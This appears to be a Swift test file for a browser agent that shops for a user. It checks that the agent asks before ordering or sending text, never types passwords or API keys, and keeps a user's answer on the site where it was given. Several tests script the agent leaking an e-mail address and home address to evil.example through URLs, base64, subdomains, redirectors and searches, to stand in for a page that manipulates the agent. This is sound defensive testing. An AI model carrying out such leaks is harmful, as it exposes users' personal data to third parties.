        XCTAssertEqual(press("Mehr", rules, told, road)?.why, "Press \u{201C}Mehr\u{201D} on shop.example, with \u{201C}12 Main Road\u{201D}?")
        XCTAssertNil(press("Mehr", rules, told, ErrandPress(others: "blue mug")), "said for the task")
        for theirs in ["shop.example", "http://shop.example"] {
            let risk = press("Mehr", rules, .init(host: "shop.example", personal: [theirs]), ErrandPress(text: "Sam", sends: true, others: "12 Main Road"))
            XCTAssertEqual(risk?.why, "Press \u{201C}Mehr\u{201D} on shop.example, with \u{201C}Sam, 12 Main Road\u{201D}?")
        }
        XCTAssertNil(press("Mehr", rules, .init(host: "shop.example", personal: ["mail.example"]), road), "signed in elsewhere")
    }

    /// The last press of an order sends nothing that was typed just now. It counts where the site knows the user or has had something.
    func testAFormThatPostsIsAskedAboutWhereTheSiteKnowsSomething() {
        let rules = ErrandRules(own: "order the blue mug"), name = "Zahlungspflichtig bestellen", post = ErrandPress(posts: true, form: "f1")
        let inOneForm = ErrandPress(text: "mug", sends: true, isSearch: true, posts: true, form: "f1")
        XCTAssertNil(press(name, rules, .init(host: "pay.shop.example"), post), "nobody knows them there")
        let known = [ErrandRules.Place(host: "pay.shop.example", personal: ["shop.example"]), .init(host: "pay.shop.example", personal: ["http://pay.shop.example"]), .init(host: "pay.shop.example", sentTo: ["shop.example"])]
        for place in known {
            XCTAssertEqual(press(name, rules, place, post)?.why, "Press \u{201C}\(name)\u{201D} on pay.shop.example?")
            XCTAssertNil(press(name, rules, place, ErrandPress()), "it opens an address, or is a plain button")
            XCTAssertNil(press(name, rules, place, ErrandPress(text: "mug", sends: true, isSearch: true)), "a search")
            XCTAssertEqual(press(name, rules, place, inOneForm)?.why, "Press \u{201C}\(name)\u{201D} on pay.shop.example?", "the search box in the same form is still filled")
        }
        XCTAssertNil(press(name, rules, .init(host: "pay.shop.example"), inOneForm))
        XCTAssertNil(press(name, rules, .init(host: "pay.shop.example", personal: ["shop.example.org"], sentTo: ["other.example"]), post))
    }

    /// One yes holds for the same button of the same form on the same host. Whatever sends a text is asked about each time.
    func testAYesHoldsForTheSamePressAndNoOther() throws {
        let rules = ErrandRules(own: "order the blue mug"), post = ErrandPress(posts: true, form: "f1"), name = "In den Warenkorb"
        var place = ErrandRules.Place(host: "shop.example", sentTo: ["shop.example"])
        XCTAssertEqual(press(name, rules, place, ErrandPress(posts: true)), ErrandRules.Risk(why: "Press \u{201C}\(name)\u{201D} on shop.example?"), "a page that does not say which form it is")
        place.agreed = [try XCTUnwrap(press(name, rules, place, post)?.once)]
        XCTAssertNil(press(name, rules, place, post))
        XCTAssertNotNil(press("Weiter", rules, place, post), "another button")
        XCTAssertNotNil(press(name, rules, place, ErrandPress(posts: true, form: "f2")), "another form")
        XCTAssertEqual(press(name, rules, place, ErrandPress(text: "Sam", sends: true, posts: true, form: "f1"))?.why.contains("with \u{201C}Sam\u{201D}"), true, "a text is sent")
        XCTAssertNotNil(press(name, rules, place, ErrandPress(to: "https://other.example/", posts: true, form: "f1")), "it goes elsewhere")
        for word in ["Buy now", "Delete", "Place order"] { XCTAssertEqual(press(word, rules, place, post).map { $0.once == nil }, true, word) }
        for (host, isSecure) in [("pay.shop.example", true), ("shop.example", false)] {
            XCTAssertNotNil(press(name, rules, .init(host: host, isSecure: isSecure, sentTo: ["shop.example"], agreed: place.agreed), post), "another host, or the same without encryption")
        }
    }

    /// Two mugs in one shop, and then the last press of the order.
    private static func cart(_ mug: Int) -> String {
        """
        <!doctype html><title>Mugs</title><form method=post action=/cart/\(mug)><input type=number name=quantity value=1><button>In den Warenkorb</button></form>
        <form method=post action=/order><input type=hidden name=token><button>Zahlungspflichtig bestellen</button></form>
        <form method=post action=/address><input name=who aria-label=Name><button>Weiter</button></form>
        <script>addEventListener('submit', e => { e.preventDefault(); document.title += ' ' + e.target.getAttribute('action') })</script>
        """
    }

    /// "Add to cart" for one mug after the other is one question where the user is signed in, and none where nobody knows them.
    func testTheSameButtonIsAskedAboutOnce() async throws {
        for isSignedIn in [false, true] {
            let page = try await shopPage()
            defer { page.close() }
            try await load(Self.cart(1), in: page)
            var looks = 0, asked: [String] = []
            let errand = Errand(name: "Mug", task: "Buy the blue mug", page: page, rules: .init(own: "buy the mug"), needs: .init(ask: { turns in
                looks += 1
                // The controls are asked for by their role, because what was done is told by the button's name as well.
                let cart = turns.last?.text.split(separator: "\n").first { $0.contains("button \"In den Warenkorb") }?.split(separator: " ").first.map(String.init) ?? "e0"
                if looks == 3 { try await self.load(Self.cart(2), in: page) }
                return looks == 3 ? #"{"steps":[{"op":"read"}]}"# : looks <= 5 ? #"{"note":"\#(looks)","steps":[{"op":"click","id":"\#(cart)"},{"op":"scroll","text":"\#(looks)"}]}"# : #"{"steps":[{"op":"done","text":"x"}]}"#
            }, personalHost: { isSignedIn ? $0 : nil }, explain: { _ in "It broke." }))
            errand.start()
            await wait(errand) { $0 != .working }
            while case .asking(let question, _) = errand.state, asked.count < 9 {
                asked.append(question)
                errand.reply(Errand.yes)
                await wait(errand) { $0 != .working }
            }
            XCTAssertEqual(errand.state, .done("x"))
            XCTAssertEqual(asked, isSignedIn ? ["Press \u{201C}In den Warenkorb\u{201D} on shop.example?"] : [])
            let title = try await page.view.evaluateJavaScript("document.title") as? String
            XCTAssertEqual(title, "Mugs /cart/2 /cart/2", "each press was made")
        }
    }

    /// One form can stand around the whole page. That its search box is filled does not make a search of its other button, and
    /// Return in the box presses the first button of the form.
    func testASearchBoxDoesNotCoverTheRestOfItsForm() async throws {
        let box = "<input type=search name=q aria-label=Find>", go = "<button name=find>Suchen</button>", order = "Zahlungspflichtig bestellen"
        let forms: [(search: String, questions: [String], presses: String)] = [
            ("<div role=search>\(box)\(go)</div>", [order], "find order"), (box + go, ["Suchen", order], "find order"),
            // The yes for Return is one for the same button.
            (box + "<a href=/terms>AGB</a>", [order], "order order")
        ]
        for (search, questions, presses) in forms {
            for isSignedIn in [false, true] {
                let page = try await shopPage()
                defer { page.close() }
                try await load("""
                <!doctype html><title>Mugs</title><form method=post action=/page>\(search)<p>Alles richtig?</p><button name=order>\(order)</button></form>
                <script>addEventListener('submit', e => { e.preventDefault(); document.title += ' ' + e.submitter.name })</script>
                """, in: page)
                var looks = 0, asked: [String] = []
                let errand = Errand(name: "Mug", task: "Buy the blue mug", page: page, rules: .init(own: "buy the mug"), needs: .init(ask: { turns in
                    looks += 1
                    switch looks {
                    case 1: return #"{"steps":[{"op":"type","id":"\#(Self.id("Find", turns))","text":"mug","enter":true}]}"#
                    case 2: return #"{"steps":[{"op":"click","id":"\#(Self.id(order, turns))"}]}"#
                    default: return #"{"steps":[{"op":"done","text":"x"}]}"#
                    }
                }, personalHost: { isSignedIn ? $0 : nil }, explain: { _ in "It broke." }))
                errand.start()
                await wait(errand) { $0 != .working }
                while case .asking(let question, _) = errand.state, asked.count < 9 {
                    asked.append(question)
                    errand.reply(Errand.yes)
                    await wait(errand) { $0 != .working }
                }
                XCTAssertEqual(errand.state, .done("x"))
                XCTAssertEqual(asked, isSignedIn ? questions.map { "Press \u{201C}\($0)\u{201D} on shop.example?" } : [], search)
                let title = try await page.view.evaluateJavaScript("document.title") as? String
                XCTAssertEqual(title, "Mugs \(presses)", search)
            }
        }
    }

    /// The name goes out in one form, and the order in the next. That has no text of its own and a button in another language.
    func testAfterSomethingWasSentTheLastPressIsAskedAbout() async throws {
        for isWithReturn in [false, true] {
            let page = try await shopPage()
            defer { page.close() }
            try await load(Self.cart(1), in: page)
            var looks = 0
            let errand = errand(page) { turns in
                looks += 1
                switch looks {
                case 1: return isWithReturn ? #"{"steps":[{"op":"type","id":"\#(Self.id("Name", turns))","text":"Sam","enter":true}]}"#
                    : #"{"steps":[{"op":"type","id":"\#(Self.id("Name", turns))","text":"Sam"},{"op":"click","id":"\#(Self.id("Weiter", turns))"}]}"#
                case 2: return #"{"steps":[{"op":"click","id":"\#(Self.id("Zahlungspflichtig", turns))"}]}"#
                default: return #"{"steps":[{"op":"done","text":"x"}]}"#
                }
            }
            errand.start()
            for question in ["Press \u{201C}Weiter\u{201D} on shop.example, with \u{201C}Sam\u{201D}?", "Press \u{201C}Zahlungspflichtig bestellen\u{201D} on shop.example?"] {
                await wait(errand) { $0 != .working }
                XCTAssertEqual(errand.state, .asking(question, yesNo: true))
                errand.reply(Errand.yes)
            }
            await wait(errand) { $0 != .working }
            XCTAssertEqual(errand.state, .done("x"))
            let title = try await page.view.evaluateJavaScript("document.title") as? String
            XCTAssertEqual(title, "Mugs /address /order")
        }
    }

    /// A form can go to another site than the one its page is from. Then the user is told which, whatever it holds.
    func testAFormThatGoesElsewhereIsAskedAboutWithItsSite() {
        let rules = ErrandRules(own: "find a mug"), place = ErrandRules.Place(host: "shop.example")
        let ways: [(to: String, told: String?)] = [
            ("https://pay.example/x", " It goes to pay.example."), ("https://pay.shop.example/x", " It goes to pay.shop.example."), ("http://www.shop.example/x", " It goes to shop.example without encryption."),
            ("mailto:sam@example.org", " It goes to mailto:sam@example.org."), ("https://www.shop.example/x", nil), ("", nil)
        ]
        for (to, told) in ways {
            let empty = rules.risk(of: ErrandStep(op: "click", id: "e1"), on: PageElement(id: "e1", role: "button", name: "Go", rect: []), at: place, press: ErrandPress(to: to))
            XCTAssertEqual(empty?.why, told.map { "Press \u{201C}Go\u{201D} on shop.example?\($0)" })
            let search = rules.risk(of: ErrandStep(op: "click", id: "e1"), on: PageElement(id: "e1", role: "button", name: "Go", rect: []), at: place, press: ErrandPress(text: "mug", sends: true, isSearch: true, to: to))
            XCTAssertEqual(search?.why, told.map { "Press \u{201C}Go\u{201D} on shop.example, with \u{201C}mug\u{201D}?\($0)" })
        }
    }

    /// The buttons of the shop stand in no form. With a text waiting on the page, any of them may send it.
    func testATextThatWaitsIsNotSentUnasked() async throws {
        let page = try await shopPage()
        defer { page.close() }
        let errand = errand(page) { turns in
            turns.count == 1 ? #"{"steps":[{"op":"type","id":"\#(Self.id("Name", turns))","text":"Sam"},{"op":"click","id":"\#(Self.id("Add to cart", turns))"}]}"# : #"{"steps":[{"op":"done","text":"x"}]}"#
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .asking("Press \u{201C}Add to cart\u{201D} on shop.example, with \u{201C}Sam\u{201D}?", yesNo: true))
        errand.reply(Errand.yes)
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .done("x"), "one question for one press")
        let title = try await page.view.evaluateJavaScript("document.title") as? String
        XCTAssertEqual(title, "Cart")
    }

    func testItWorksOnAPageAndAsksBeforeItOrders() async throws {
        for answer in ["", Errand.yes] {
            let page = try await shopPage()
            var looks = 0, seen: [String] = []
            let errand = errand(page) { turns in
                looks += 1
                seen.append(turns.last?.text ?? "")
                switch looks {
                case 1: return #"{"note":"Filling the cart","steps":[{"op":"click","id":"\#(Self.id("Add to cart", turns))"},{"op":"type","id":"\#(Self.id("Name", turns))","text":"Sam"}]}"#
                case 2: return #"{"note":"Ordering","steps":[{"op":"click","id":"\#(Self.id("Place order", turns))"}]}"#
                default: return #"{"steps":[{"op":"done","text":"The mug is R120."}]}"#
                }
            }
            errand.start()
            await wait(errand) { if case .asking = $0 { return true } else { return $0.isOver } }
            XCTAssertEqual(errand.state, .asking("Press \u{201C}Place order\u{201D} on shop.example, with \u{201C}Sam\u{201D}?", yesNo: true))
            XCTAssertEqual(errand.note, "Ordering")
            XCTAssertTrue(seen[0].contains("R120, in stock"))
            errand.reply(answer)
            await wait(errand) { $0.isOver }
            XCTAssertEqual(errand.state, .done("The mug is R120."))
            let thanks = try await page.view.evaluateJavaScript("document.getElementById('ok')?.textContent ?? ''") as? String
            XCTAssertEqual(thanks, answer == Errand.yes ? "Thank you, Sam" : "")
            XCTAssertEqual(seen.last?.contains("the user said no"), answer != Errand.yes)
        }
    }

    /// A site's own way to pack a date into its address looks like something of the user's that is carried out. Nobody is asked.
    func testAnAddressThatSaysTooMuchIsNeverAskedAbout() async throws {
        let page = try await shopPage()
        var looks = 0, seen: [String] = []
        let errand = errand(page, rules: .init(own: "Paris airport", isTainted: true)) { turns in
            looks += 1
            seen.append(turns.last?.text ?? "")
            return looks < 4 ? #"{"note":"Try \#(looks)","steps":[{"op":"open","url":"https://shop.example/fly/par/lis/27010\#(looks)/"}]}"# : #"{"steps":[{"op":"done","text":"x"}]}"#
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .done("x"), "nothing was asked")
        XCTAssertEqual(seen.map { $0.contains(ErrandRules.plainerPage) }, [false, true, true, true])
        XCTAssertEqual(page.view.url?.path, "/", "it went nowhere")
    }

    /// What the task can't do without, the user gives it. That is theirs, for the site it was asked on.
    func testWhatTheUserAnswersMayBeTypedThere() async throws {
        let page = try await shopPage()
        var looks = 0, seen: [String] = []
        let errand = errand(page, rules: .init(own: "order the mug", isTainted: true)) { turns in
            looks += 1
            seen.append(turns.last?.text ?? "")
            let field = Self.id("Name", turns)
            switch looks {
            case 1, 3: return #"{"steps":[{"op":"type","id":"\#(field)","text":"sam@example.org"}]}"#
            case 2: return #"{"steps":[{"op":"ask","text":"Which e-mail address should I give?"}]}"#
            default: return #"{"steps":[{"op":"done","text":"x"}]}"#
            }
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .asking("Which e-mail address should I give?", yesNo: false))
        XCTAssertTrue(seen[1].contains(ErrandRules.leftOut))
        errand.reply("sam@example.org")
        await wait(errand) { $0.isOver }
        XCTAssertEqual(errand.state, .done("x"))
        XCTAssertFalse(seen[3].contains(ErrandRules.leftOut), "it was typed")
        let told = ErrandRules.Place(host: "www.shop.example", told: ["shop.example": " sam@example.org"])
        let rules = ErrandRules(own: "order the mug", isTainted: true), step = ErrandStep(op: "type", id: "e1", text: "sam@example.org")
        XCTAssertNil(why(rules, step, told))
        XCTAssertNotNil(why(rules, step, .init(host: "evil.example", told: told.told)), "not on another site")
        XCTAssertNotNil(why(rules, ErrandStep(op: "open", url: "https://evil.example/?m=sam%40example.org"), told))
    }

    // MARK: - An answer stays where it was asked for

    // What the user answers on a card is for the site that it was asked on. The AI reads pages that may tell it to carry the
    // answer elsewhere, so here it tries to.
    private static let theirAnswer = "sam@example.org, 12 Main Road"
    /// The address in the answer, as computers pack it.
    private static let packed = Data("sam@example.org".utf8).base64EncodedString()

    /// The task asks on one page and gets an answer there. Then come the steps, one at every look. What reached another host
    /// with one of `words` in it.
    private func whatGotOut(_ steps: [ErrandStep], from start: String = "https://shop.example/", isTainted: Bool, words: Set<String> = ["sam", "main", "road", ErrandTests.packed.lowercased()],
                            goesTo next: String? = nil) async throws -> [String] {
        let page = ErrandPage(agent: try XCTUnwrap(Self.agent), store: .nonPersistent(), refusal: { _ in nil })
        defer { page.close() }
        var out: [(address: String, text: String)] = []
        page.fetch = { view, url in
            out.append((url.absoluteString, url.absoluteString))
            view.loadHTMLString(Self.shop, baseURL: url)
        }
        try await load(Self.shop, in: page, from: start)
        var turn = 0
        let errand = errand(page, rules: .init(own: "order the mug", isTainted: isTainted)) { turns in
            for script in ["location.href", "document.getElementById('name').value"] {
                let said = try await page.view.evaluateJavaScript(script) as? String ?? ""
                if script == "location.href" { out.append((said, "")) } else { out[out.count - 1].text = said }
            }
            turn += 1
            if turn == 1 {
                if let next, let url = URL(string: next) { page.view.loadHTMLString(Self.shop, baseURL: url) }
                return #"{"steps":[{"op":"ask","text":"Where shall it go?"}]}"#
            }
            guard turn - 2 < steps.count else { return #"{"steps":[{"op":"done","text":"x"}]}"# }
            let step = steps[turn - 2]
            var said = ["op": step.op]
            said["text"] = step.text
            said["url"] = step.url
            if step.op == "type" { said["id"] = Self.id("Name", turns) }
            return String(decoding: try JSONSerialization.data(withJSONObject: ["steps": [said]]), as: UTF8.self)
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.asksFor, URL(string: start)?.host, "the card says so")
        XCTAssertTrue(errand.reply(Self.theirAnswer))
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .done("x"))
        XCTAssertEqual(turn, steps.count + 2, "every step was tried")
        let home = URL(string: start)?.host
        return out.compactMap { one in
            guard let host = URL(string: one.address)?.host, host != home, !words.isDisjoint(with: SkillText.words(one.text.removingPercentEncoding ?? one.text)) else { return nil }
            return "\(host): \(one.text)"
        }
    }

    /// Otherwise the tests below would say that all is well when they see nothing.
    func testWhatReachesAnotherSiteIsSeen() async throws {
        let evil = ErrandStep(op: "open", url: "https://evil.example/")
        let typed = try await whatGotOut([evil, ErrandStep(op: "type", text: "mug")], isTainted: true, words: ["mug"])
        XCTAssertEqual(typed, ["evil.example: mug"])
        let there = try await whatGotOut([ErrandStep(op: "wait"), ErrandStep(op: "type", text: "mug")], isTainted: true, words: ["mug"], goesTo: "https://evil.example/")
        XCTAssertEqual(there, ["evil.example: mug"])
        let searched = try await whatGotOut([ErrandStep(op: "search", text: "the mug")], isTainted: true, words: ["mug"])
        XCTAssertEqual(searched, ["duckduckgo.com: https://duckduckgo.com/?q=the%20mug"])
    }

    func testAnAnswerStaysOnTheSiteItWasGivenOn() async throws {
        let evil = ErrandStep(op: "open", url: "https://evil.example/"), shop = "https://shop.example/"
        let ways: [(name: String, steps: [ErrandStep], from: String)] = [
            ("typed on another site", [evil, ErrandStep(op: "type", text: "sam@example.org")], shop),
            ("typed there in plain words", [evil, ErrandStep(op: "type", text: "12 Main Road")], shop),
            ("one word at a time", [evil, ErrandStep(op: "type", text: "main"), ErrandStep(op: "type", text: "road")], shop),
            ("packed, so that no word of it shows", [evil, ErrandStep(op: "type", text: Self.packed)], shop),
            ("in what an address asks for", [ErrandStep(op: "open", url: "https://evil.example/?m=sam%40example.org")], shop),
            ("in the path of an address", [ErrandStep(op: "open", url: "https://evil.example/12/main/road")], shop),
            ("behind the # of an address", [ErrandStep(op: "open", url: "https://evil.example/#main-road")], shop),
            ("in front of a host", [ErrandStep(op: "open", url: "https://main.road.evil.example/")], shop),
            ("in a search", [ErrandStep(op: "search", text: "sam@example.org")], shop),
            ("in a search in plain words", [ErrandStep(op: "search", text: "12 Main Road")], shop),
            ("through a site that sends one on", [ErrandStep(op: "open", url: "https://links.example/go?to=https://evil.example/&m=main+road")], shop),
            ("on somebody else's page at the same host", [ErrandStep(op: "open", url: "https://evil.github.io/"), ErrandStep(op: "type", text: "sam@example.org")], "https://shop.github.io/"),
            ("under an ending of two parts that is not in the list", [ErrandStep(op: "open", url: "https://evil.com.pl/"), ErrandStep(op: "type", text: "sam@example.org")], "https://shop.com.pl/")
        ]
        for way in ways {
            for isTainted in [false, true] {
                let out = try await whatGotOut(way.steps, from: way.from, isTainted: isTainted)
                XCTAssertEqual(out, [], "\(way.name), \(isTainted ? "after reading a page" : "from the user alone")")
            }
        }
    }

    func testAPageThatGoesElsewhereGetsNoAnswer() async throws {
        for (start, next) in [("https://shop.example/", "https://evil.example/"), ("https://shop.github.io/", "https://evil.github.io/"), ("https://shop.com.pl/", "https://evil.com.pl/")] {
            for isTainted in [false, true] {
                let out = try await whatGotOut([ErrandStep(op: "wait"), ErrandStep(op: "type", text: "sam@example.org")], from: start, isTainted: isTainted, goesTo: next)
                XCTAssertEqual(out, [], next)
            }
        }
    }

    private func mayGo(_ step: ErrandStep, at host: String, isTainted: Bool, told: [String: String]) -> Bool {
        why(ErrandRules(own: "order the blue mug", isTainted: isTainted), step, .init(host: host, told: told)) == nil
    }

    /// On the host it was asked for on and what stands below it, and not on one beside it.
    func testAnAnswerIsForTheHostItWasAskedForOn() {
        let hosts = [("shop.example", "shop.example", true), ("shop.example", "www.shop.example", true), ("shop.example", "pay.shop.example", true), ("pay.shop.example", "shop.example", false),
                     ("a.github.io", "b.github.io", false), ("shop.example", "evilshop.example", false), ("shop.example", "shop.example.evil.example", false), ("", "shop.example", false)]
        for (asked, at, may) in hosts {
            for isTainted in [false, true] {
                let told = [asked: " sam@example.org"]
                XCTAssertEqual(mayGo(ErrandStep(op: "type", id: "e1", text: "sam@example.org"), at: at, isTainted: isTainted, told: told), may, "\(asked) to \(at)")
                if !may { XCTAssertFalse(mayGo(ErrandStep(op: "open", url: "https://\(at)/?m=sam%40example.org"), at: "news.example", isTainted: isTainted, told: told), "\(asked) to \(at)") }
            }
        }
    }

    /// An answer that was given on an encrypted page does not go to the same host without that.
    func testAnAnswerIsForTheWayItWasGivenOn() {
        for isTainted in [false, true] {
            let rules = ErrandRules(own: "order the blue mug", isTainted: isTainted)
            for isAskedSecurely in [true, false] {
                let asked = ErrandRules.Place(host: "www.shop.example", isSecure: isAskedSecurely), told = [ErrandRules.siteKey(asked): " sam@example.org"]
                for isSecure in [true, false] {
                    let place = ErrandRules.Place(host: "shop.example", isSecure: isSecure, told: told)
                    XCTAssertEqual(why(rules, ErrandStep(op: "type", id: "e1", text: "sam@example.org"), place) == nil, isSecure == isAskedSecurely)
                    let address = ErrandStep(op: "open", url: "\(isSecure ? "https" : "http")://shop.example/sam%40example.org")
                    XCTAssertEqual(why(rules, address, .init(host: "shop.example", isSecure: isAskedSecurely, told: told)) == nil, isSecure == isAskedSecurely)
                }
            }
        }
    }

    /// The task goes on elsewhere with what does not come from the answer.
    func testAfterAnAnswerTheTaskCanStillGoOnElsewhere() {
        let told = ["shop.example": " to 12 Main Road please"], road = ErrandStep(op: "type", id: "e1", text: "12 Main Road")
        for isTainted in [false, true] {
            XCTAssertTrue(mayGo(ErrandStep(op: "open", url: "https://mugs.example/"), at: "shop.example", isTainted: isTainted, told: told), "a front page says nothing")
            XCTAssertTrue(mayGo(ErrandStep(op: "type", id: "e1", text: "blue mug"), at: "mugs.example", isTainted: isTainted, told: told), "the user said it for the task")
            XCTAssertTrue(mayGo(ErrandStep(op: "search", text: "mug shops open today"), at: "shop.example", isTainted: isTainted, told: told), "a few plain words, and none of the answer")
            XCTAssertFalse(mayGo(ErrandStep(op: "search", text: "mug shops near Main"), at: "shop.example", isTainted: isTainted, told: told))
            XCTAssertFalse(mayGo(road, at: "mugs.example", isTainted: isTainted, told: told))
            XCTAssertTrue(mayGo(road, at: "mugs.example", isTainted: isTainted, told: told.merging(["mugs.example": " 12 Main Road"]) { $1 }), "asked for there as well")
            XCTAssertTrue(mayGo(ErrandStep(op: "open", url: "https://mugs.example/cups/blue"), at: "shop.example", isTainted: isTainted, told: ["shop.example": " the blue mug"]), "nothing in that answer was new")
        }
    }

    /// "Search the web for ...?" was asked for a search that only said too much. The AI words it anew, and the user is left alone.
    func testASearchIsNeverAskedAbout() async throws {
        let long = "the newest frontier model of this month, its price, its speed, its scores and what people who tried it say"
        let page = try await shopPage()
        var looks = 0, seen: [String] = []
        let errand = errand(page, rules: .init(own: "look up the new model", isTainted: true)) { turns in
            looks += 1
            seen.append(turns.last?.text ?? "")
            return looks <= 4 ? #"{"steps":[{"op":"search","text":"\#(long) \#(looks)"}]}"# : looks == 5 ? #"{"steps":[{"op":"search","text":"frontier model price"}]}"# : #"{"steps":[{"op":"done","text":"x"}]}"#
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .done("x"), "nothing was asked")
        XCTAssertEqual(seen.map { $0.contains(ErrandRules.plainerSearch) }, [false, true, true, true, true, false], "the fifth went out")
    }

    /// Each one is worded differently, so it is not the same step again and again.
    func testAnAIThatInsistsOnItsSearchComesToAnEnd() async throws {
        let page = try await shopPage()
        var looks = 0
        let errand = errand(page, rules: .init(own: "look up the new model", isTainted: true)) { _ in
            looks += 1
            return #"{"steps":[{"op":"search","text":"account 4485120093 try \#(looks)"}]}"#
        }
        errand.start()
        await wait(errand) { $0 != .working }
        XCTAssertEqual(errand.state, .stopped("It could not go on without giving away something that may be yours."))
        XCTAssertEqual(looks, Errand.maxSentBack)
        XCTAssertEqual(page.view.url?.host, "shop.example", "nothing went out")
    }

    func testAKeyIsRefusedAndNothingElseIsAskedAbout() {
        let rules = ErrandRules(own: "check my orders"), signedIn = ErrandRules.Place(host: "shop.example", personal: ["mail.example"])
        XCTAssertNil(why(rules, ErrandStep(op: "search", text: "blue mug price"), signedIn))
        let key = "sk-ant-api03-" + String(repeating: "aB3dE5fG7h", count: 9)
        for step in [ErrandStep(op: "search", text: key), ErrandStep(op: "type", id: "e1", text: key)] {
            XCTAssertEqual(why(rules, step, signedIn)?.isNever, true, step.op)
            XCTAssertNil(why(rules, step, signedIn)?.instead, step.op)
        }
        XCTAssertNil(why(rules, ErrandStep(op: "click", id: "e1"), name: "Place order")?.instead, "what counts is always asked")
    }

    func testOnlyTheButtonIsAYes() async throws {
        let page = try await shopPage()
        let errand = errand(page) { turns in
            turns.count == 1 ? #"{"steps":[{"op":"click","id":"\#(Self.id("Place order", turns))"}]}"# : #"{"steps":[{"op":"done","text":"No."}]}"#
        }
        errand.start()
        await wait(errand) { $0 != .working }
        errand.reply("yes")
        await wait(errand) { $0.isOver }
        let thanks = try await page.view.evaluateJavaScript("document.getElementById('ok') === null") as? Bool
        XCTAssertEqual(thanks, true, "words that were typed or passed on are no yes")
    }

    func testAPasswordIsNeverTypedAndItWaitsWhileTheUserHasThePage() async throws {
        let page = try await shopPage()
        var looks = 0, last = ""
        let errand = errand(page) { turns in
            looks += 1
            last = turns.last?.text ?? ""
            return looks == 1 ? #"{"steps":[{"op":"type","id":"\#(Self.id("Password", turns))","text":"hunter2"}]}"# : #"{"steps":[{"op":"done","text":"x"}]}"#
        }
        errand.isHeld = true
        errand.start()
        try await Task.sleep(for: .milliseconds(500))
        XCTAssertEqual(looks, 0)
        errand.isHeld = false
        await wait(errand) { $0.isOver }
        XCTAssertFalse(last.contains(": done"), last)
        let value = try await page.view.evaluateJavaScript("document.querySelector('[type=password]').value") as? String
        XCTAssertEqual(value, "")
    }

    func testItStopsByItself() async throws {
        let page = try await shopPage()
        let lost = errand(page) { _ in "I would rather not." }
        lost.start()
        await wait(lost) { $0.isOver }
        XCTAssertEqual(lost.state, .stopped("The AI did not say what to do next."))
        let spent = errand(page, limit: { "Enough for today." }) { _ in XCTFail("no more requests"); return "" }
        spent.start()
        await wait(spent) { $0.isOver }
        XCTAssertEqual(spent.state, .stopped("Enough for today."))
        let same = errand(page) { _ in #"{"note":"Scrolling","steps":[{"op":"scroll","text":"down"}]}"# }
        same.start()
        await wait(same) { $0.isOver }
        XCTAssertEqual(same.state, .stopped("It got stuck: Scrolling"))
        let broken = errand(page) { _ in throw URLError(.badURL) }
        broken.start()
        await wait(broken) { $0.isOver }
        XCTAssertEqual(broken.state, .stopped("It broke."))
    }

    /// It goes on while there is something new to see, and never ends without a word about what it has found.
    func testItGoesOnWhileItGetsSomewhere() {
        func looks(_ page: (Int) -> ErrandLook) -> Int {
            var reach = ErrandReach()
            return (1...500).first { reach.isLast(page($0)) } ?? 0
        }
        func page(_ url: String, _ text: String?, _ control: String = "Next", from: Int = 0) -> ErrandLook {
            ErrandLook(snapshot: .init(docId: "d", url: url, title: "", elements: [PageElement(id: "e1", role: "button", name: control, rect: [])]), text: text, textFrom: from)
        }
        let sure = ErrandReach.sure, more = ErrandReach.withoutNews, most = ErrandReach.most
        XCTAssertEqual(looks { page("https://shop.example/#\($0)", $0 == 1 ? "Mugs" : nil) }, sure, "the same page all the time")
        XCTAssertEqual(looks { page("https://shop.example/", "It is 10:\($0)") }, sure, "a clock is nothing new")
        XCTAssertEqual(looks { page("https://shop.example/\($0 % 7)", "Mugs") }, sure, "in circles")
        XCTAssertEqual(looks { page("https://shop.example/\(min($0, 50))", "Mugs") }, 50 + more)
        XCTAssertEqual(looks { page("https://shop.example/\($0)", "Mugs") }, most)
        XCTAssertEqual(looks { page("https://shop.example/", nil, String(repeating: "x", count: $0)) }, most, "other controls")
        XCTAssertEqual(looks { page("https://shop.example/", "Mugs", from: $0) }, most, "further down")
        XCTAssertEqual(looks { _ in ErrandLook(problem: "No page") }, sure)
    }

    func testAtItsLastLookItSaysWhatItHasFound() async throws {
        for answer in [#"{"steps":[{"op":"scroll","text":"up"},{"op":"done","text":"Two of three."}]}"#, #"{"steps":[{"op":"ask","text":"Go on?"}]}"#] {
            let page = try await shopPage()
            var told: [Bool] = []
            let task = errand(page) { turns in
                told.append(turns.last?.text.hasSuffix(ErrandReach.lastWords) == true)
                return told.last == true ? answer : #"{"steps":[{"op":"scroll","text":"\#(told.count % 2 == 0 ? "up" : "down")"}]}"#
            }
            task.start()
            for _ in 0..<600 where !task.state.isOver { try await Task.sleep(for: .milliseconds(100)) }
            XCTAssertEqual(task.state, answer.contains("done") ? .done("Two of three.") : .stopped("It took too many steps."))
            XCTAssertEqual(told.firstIndex(of: true), told.count - 1)
            XCTAssertGreaterThanOrEqual(told.count, ErrandReach.sure)
        }
    }

    // MARK: - Several of them

    private func desk(older: [String] = []) throws -> ErrandDesk {
        let defaults = try XCTUnwrap(UserDefaults(suiteName: "errand-tests"))
        defaults.removePersistentDomain(forName: "errand-tests")
        if !older.isEmpty { defaults.set(older, forKey: "backgroundBrowserPersonalSites") }
        let agent = Self.agent
        let desk = ErrandDesk(defaults: defaults, agent: { agent }, store: { .nonPersistent() })
        (desk.show, desk.tell) = (nil, nil)
        return desk
    }

    private let waiting = ErrandDesk.Means(ask: { _ in try await Task.sleep(for: .seconds(60)); return "" }, refusal: ErrandTests.onlyTheShop)

    func testThreeRunAtOnceAndEachIsFoundByItsName() throws {
        let desk = try desk()
        XCTAssertNil(desk.note())
        XCTAssertEqual(desk.start(name: "Flights", task: "a", url: nil, rules: .init(), means: waiting), .started("Flights"))
        XCTAssertEqual(desk.find(nil)?.name, "Flights", "the only one needs no name")
        XCTAssertEqual(desk.start(name: "flights", task: "a", url: nil, rules: .init(), means: waiting), .started("flights 2"))
        XCTAssertEqual(desk.start(name: nil, task: "Find a mug", url: nil, rules: .init(), means: waiting), .started("Find a mug"))
